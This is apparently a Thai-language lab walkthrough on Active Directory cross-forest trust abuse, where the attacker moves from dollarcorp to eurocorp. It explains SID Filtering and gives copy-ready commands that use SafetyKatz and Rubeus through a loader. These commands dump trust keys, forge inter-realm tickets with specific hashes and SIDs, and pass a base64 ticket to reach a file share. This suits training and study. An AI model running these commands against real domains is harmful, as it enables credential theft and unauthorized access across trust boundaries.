# Cross Trust Attack กลุ่มที่ 2 — ข้าม Forest

---

## ก่อนอื่นต้องเข้าใจความต่างจากกลุ่มที่ 1

---

## กลุ่มที่ 1 vs กลุ่มที่ 2

```
กลุ่มที่ 1 (Child → Parent)
→ อยู่ใน Forest เดียวกัน
→ ใช้ sIDHistory ได้
→ ได้สิทธิ์ Enterprise Admin เลย!

กลุ่มที่ 2 (Cross Forest)
→ ต่าง Forest กัน
→ ใช้ sIDHistory ไม่ได้!
→ ได้แค่สิทธิ์ที่ Trust อนุญาตเท่านั้น
```

---

## ทำไม sIDHistory ใช้ไม่ได้ข้าม Forest?

เพราะ Windows มีระบบป้องกันชื่อ **SID Filtering** ครับ

```
ภายใน Forest เดียวกัน → เชื่อถือ sIDHistory
ข้าม Forest            → SID Filtering บล็อก sIDHistory ทันที!
```

เปรียบเหมือน

```
ภายในบริษัทเดียวกัน  → บัตรพนักงานเก่าใช้ได้
ข้ามไปบริษัทอื่น     → บัตรพนักงานเก่าใช้ไม่ได้เลย
                        ต้องแสดงบัตรที่บริษัทนั้นยอมรับเท่านั้น
```

---

## Forest ในแล็บนี้

```
moneycorp.local
    └── dollarcorp.moneycorp.local  ← เราอยู่ตรงนี้
    
eurocorp.local                      ← เป้าหมาย
    └── eu.eurocorp.local
            └── eu-sql
```

มี External Trust ระหว่าง dollarcorp และ eurocorp ครับ

---

## เป้าหมายของกลุ่มที่ 2

```
ไม่ใช่การได้ DA ของ eurocorp ครับ!

แต่คือ → เข้าถึง SharedwithDCorp Share 
          บน DC ของ eurocorp.local
```

---

## ขั้นตอนการโจมตี

**ขั้นที่ 1 — ดึง Trust Key ของ External Trust**

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "lsadump::evasive-trust /patch"
```

```powershell
C:\Users\Public\Loader.exe -path http://127.0.0.1:8080/SafetyKatz.exe -args "lsadump::evasive-trust /patch" "exit"
```

หรือ

```powershell
SafetyKatz.exe -Command '"lsadump::lsa /patch"'
```

→ ได้ **NTLM Hash ของ External Trust Key** มาครับ

---

**ขั้นที่ 2 — Forge Inter-realm TGT**

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/EUROCORP.LOCAL /rc4:8dcfee918b47ef114e831d49b53b7704 /domain:eurocorp.local /sid:S-1-5-21-719815819-3726368948-3917688648 /sids:S-1-5-21-335606122-960912869-3279953914-519 /ldap /user:Administrator /nowrap
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/eurocorp.local /domain:eurocorp.local /rc4:8dcfee918b47ef114e831d49b53b7704 /sid:S-1-5-21-719815819-3726368948-3917688648 /ldap /user:Administrator /nowrap
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/DOLLARCORP.MONEYCORP.LOCAL /rc4:163373571e6c3e09673010fd60accdf0 /sid:S-1-5-21-719815819-3726368948-3917688648 /ldap /user:Administrator /nowrap
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:krbtgt/DOLLARCORP.MONEYCORP.LOCAL /aes256:964a5fd4834398c7760aa9c95cd7597e8494ce207abe16373d5be2e33338b92e /sid:S-1-5-21-719815819-3726368948-3917688648 /ldap /user:Administrator /nowrap
```

ค่าสำคัญครับ

```
/rc4  → NTLM Hash ของ External Trust Key
/sid  → SID ของ dollarcorp
/sids → SID ของ eurocorp ที่ Trust อนุญาต
```

→ ได้ **Forged Ticket** เป็น Base64 มาครับ

---

**ขั้นที่ 3 — เอา Ticket ไปขอเข้าถึง eurocorp**

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args asktgs /service:cifs/eurocorp-dc.eurocorp.LOCAL /dc:eurocorp-dc.eurocorp.LOCAL /ptt /ticket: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
```

→ เข้าถึง SharedwithDCorp Share บน eurocorp ได้ครับ!

---

## เปรียบเทียบกลุ่มที่ 1 และ 2

```
กลุ่มที่ 1               กลุ่มที่ 2
Trust Key ภายใน Forest   Trust Key ข้าม Forest
ใช้ sIDHistory ได้        SID Filtering บล็อก
ได้ Enterprise Admin      ได้แค่ที่ Trust อนุญาต
```

---

## สรุปง่ายๆ

```
กลุ่มที่ 1 → เหมือนย้ายแผนก แต่ยังอยู่บริษัทเดิม
             บัตรเก่าใช้ได้ → ได้สิทธิ์สูงสุด

กลุ่มที่ 2 → ข้ามไปบริษัทอื่น
             บัตรเก่าใช้ไม่ได้ → ได้แค่ห้องที่เขาอนุญาต
```

---

อยากไปดูกลุ่มที่ 3 MSSQL Database Links ต่อเลยไหมครับ?